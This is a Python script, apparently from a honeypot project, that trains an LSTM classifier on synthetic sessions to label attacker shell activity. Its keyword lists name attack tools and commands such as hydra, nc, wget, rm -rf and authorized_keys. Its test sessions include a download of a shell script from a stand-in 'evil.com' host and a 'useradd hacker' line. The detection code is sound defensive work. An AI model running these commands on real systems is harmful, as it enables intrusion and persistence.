import os
import numpy as np
import torch
import torch.nn as nn
from torch.utils.data import Dataset, DataLoader
from sklearn.model_selection import train_test_split
from sklearn.metrics import classification_report
import joblib

MODEL_DIR = os.path.expanduser("~/ai-honeypot/ml_models/")

# ─── Label mappings ───────────────────────────────────────────────────────────

CMD_TO_IDX = {
    "recon": 0,
    "brute_force": 1,
    "lateral_movement": 2,
    "exfiltration": 3,
    "persistence": 4,
    "unknown": 5
}

PATTERN_TO_IDX = {
    "scanner":            0,
    "credential_attack":  1,
    "intrusion_attempt":  2,
    "persistence_attack": 3,
    "mixed":              4
}
IDX_TO_PATTERN = {v: k for k, v in PATTERN_TO_IDX.items()}

COMMAND_LABELS = {
    "recon": [
        "uname -a", "uname -m", "uname", "whoami", "hostname", "ifconfig",
        "ip a", "ip addr", "cat /proc/cpuinfo", "cat /etc/issue",
        "cat /etc/passwd", "free -m", "ps aux", "ps -ef", "ps | grep",
        "netstat", "ls -la", "ls -lh", "which ls", "lscpu", "w ",
        "top", "uptime", "df -h", "cat /proc", "find / -writable"
    ],
    "brute_force": [
        "hydra", "medusa", "ncrack", "chpasswd", "echo root:", "echo admin:",
        "su ", "Enter new UNIX password", "enable", "config terminal"
    ],
    "lateral_movement": [
        "ssh ", "scp ", "ping ", "nmap ", "telnet ", "ftp ",
        "nc ", "linuxshell", "/ip cloud"
    ],
    "exfiltration": [
        "wget ", "curl -O", "curl -o", "tftp ", "ftpget",
        "chmod 777", "chmod +x", ".sh; sh", "rm -rf *",
        "busybox wget", "busybox echo"
    ],
    "persistence": [
        "authorized_keys", "mkdir .ssh", "chmod -R go=",
        "crontab", "useradd", "adduser", "systemctl enable",
        "ssh-rsa", ".ssh/authorized", "history -c"
    ]
}

def classify_command(cmd):
    c = cmd.lower()
    for cat, keywords in COMMAND_LABELS.items():
        for kw in keywords:
            if kw in c:
                return cat
    return "unknown"

# ─── Generate synthetic sessions ─────────────────────────────────────────────
# Each pattern has a realistic command sequence with some noise

np.random.seed(42)

def add_noise(seq, max_len=20):
    noisy = []
    for v in seq:
        # 15% chance of slight variation
        if np.random.random() < 0.15:
            noisy.append(np.random.randint(0, 6))
        else:
            noisy.append(v)
    # Pad to max_len
    noisy = noisy[:max_len]
    noisy += [5] * (max_len - len(noisy))
    return noisy

PATTERNS = {
    "scanner": [0, 0, 0, 0, 0, 0, 0, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5],
    "credential_attack": [1, 1, 1, 1, 1, 1, 1, 1, 1, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5],
    "intrusion_attempt": [0, 0, 0, 2, 0, 2, 3, 3, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5],
    "persistence_attack": [0, 0, 0, 2, 4, 4, 4, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5],
    "mixed": [0, 1, 0, 2, 3, 0, 4, 1, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5]
}

N_PER_CLASS = 200  # enough to train without overfitting

sequences = []
for pattern_name, base_seq in PATTERNS.items():
    label = PATTERN_TO_IDX[pattern_name]
    for _ in range(N_PER_CLASS):
        seq = add_noise(base_seq)
        sequences.append((seq, label))

np.random.shuffle(sequences)
print(f"Total synthetic sessions: {len(sequences)}")
from collections import Counter
print("Distribution:", {IDX_TO_PATTERN[k]: v for k, v in Counter([s[1] for s in sequences]).items()})

# ─── Dataset ──────────────────────────────────────────────────────────────────

class SessionDataset(Dataset):
    def __init__(self, sequences):
        self.X = torch.tensor([s[0] for s in sequences], dtype=torch.long)
        self.y = torch.tensor([s[1] for s in sequences], dtype=torch.long)
    def __len__(self):
        return len(self.X)
    def __getitem__(self, idx):
        return self.X[idx], self.y[idx]

train_seq, test_seq = train_test_split(sequences, test_size=0.2, stratify=[s[1] for s in sequences], random_state=42)
train_dataset = SessionDataset(train_seq)
test_dataset = SessionDataset(test_seq)
train_loader = DataLoader(train_dataset, batch_size=32, shuffle=True)
test_loader = DataLoader(test_dataset, batch_size=32)

# ─── LSTM Model ───────────────────────────────────────────────────────────────

class AttackLSTM(nn.Module):
    def __init__(self, vocab_size, embed_dim, hidden_dim, num_layers, num_classes, dropout=0.4):
        super(AttackLSTM, self).__init__()
        self.embedding = nn.Embedding(vocab_size, embed_dim, padding_idx=5)
        self.lstm = nn.LSTM(embed_dim, hidden_dim, num_layers,
                            batch_first=True, dropout=dropout)
        self.dropout = nn.Dropout(dropout)
        self.fc = nn.Linear(hidden_dim, num_classes)

    def forward(self, x):
        x = self.embedding(x)
        out, (hn, _) = self.lstm(x)
        out = self.dropout(hn[-1])
        return self.fc(out)

VOCAB_SIZE = 6
EMBED_DIM = 16
HIDDEN_DIM = 32
NUM_LAYERS = 1
NUM_CLASSES = 5
EPOCHS = 60

model = AttackLSTM(VOCAB_SIZE, EMBED_DIM, HIDDEN_DIM, NUM_LAYERS, NUM_CLASSES, dropout=0.4)
optimizer = torch.optim.Adam(model.parameters(), lr=0.001, weight_decay=1e-4)
criterion = nn.CrossEntropyLoss()

print("\nTraining LSTM...")
for epoch in range(EPOCHS):
    model.train()
    total_loss = 0
    for X_batch, y_batch in train_loader:
        optimizer.zero_grad()
        output = model(X_batch)
        loss = criterion(output, y_batch)
        loss.backward()
        optimizer.step()
        total_loss += loss.item()
    if (epoch + 1) % 10 == 0:
        print(f"  Epoch {epoch+1}/{EPOCHS} — Loss: {total_loss/len(train_loader):.4f}")

# ─── Evaluate ─────────────────────────────────────────────────────────────────

model.eval()
all_preds, all_labels = [], []
with torch.no_grad():
    for X_batch, y_batch in test_loader:
        output = model(X_batch)
        preds = torch.argmax(output, dim=1)
        all_preds.extend(preds.numpy())
        all_labels.extend(y_batch.numpy())

print("\nClassification Report:")
print(classification_report(
    all_labels, all_preds,
    target_names=list(PATTERN_TO_IDX.keys())
))

# ─── Save ─────────────────────────────────────────────────────────────────────

torch.save(model.state_dict(), os.path.join(MODEL_DIR, "lstm_model.pt"))
joblib.dump({
    "vocab_size": VOCAB_SIZE, "embed_dim": EMBED_DIM,
    "hidden_dim": HIDDEN_DIM, "num_layers": NUM_LAYERS,
    "num_classes": NUM_CLASSES, "idx_to_pattern": IDX_TO_PATTERN
}, os.path.join(MODEL_DIR, "lstm_config.pkl"))
print("\nLSTM saved to ml_models/lstm_model.pt")

# ─── Quick test ───────────────────────────────────────────────────────────────

def predict_session(command_list):
    seq = [CMD_TO_IDX.get(classify_command(cmd), 5) for cmd in command_list]
    seq = seq[:20] + [5] * max(0, 20 - len(seq))
    x = torch.tensor([seq], dtype=torch.long)
    model.eval()
    with torch.no_grad():
        out = model(x)
        idx = torch.argmax(out, dim=1).item()
        confidence = torch.softmax(out, dim=1).max().item()
    return IDX_TO_PATTERN[idx], round(confidence * 100, 1)

print("\nQuick session predictions:")
test_sessions = [
    (["uname -a", "whoami", "free -m", "cat /proc/cpuinfo", "ls -la", "top", "w "], "scanner"),
    (["hydra -l root -P pass.txt", "hydra -l admin -P pass.txt", "medusa", "ncrack"], "credential_attack"),
    (["uname -a", "whoami", "ssh root@10.0.0.2", "ping 10.0.0.1", "wget http://evil.com/shell.sh", "chmod 777 shell.sh"], "intrusion_attempt"),
    (["whoami", "uname -a", "mkdir .ssh", "authorized_keys", "crontab -e", "useradd hacker"], "persistence_attack"),
    (["whoami", "hydra", "ssh root@10.0.0.2", "wget evil.com", "crontab"], "mixed"),
]
for cmds, expected in test_sessions:
    pred, conf = predict_session(cmds)
    status = "✅" if pred == expected else "❌"
    print(f"  {status} expected: {expected:20s} got: {pred:20s} ({conf}% confidence)")
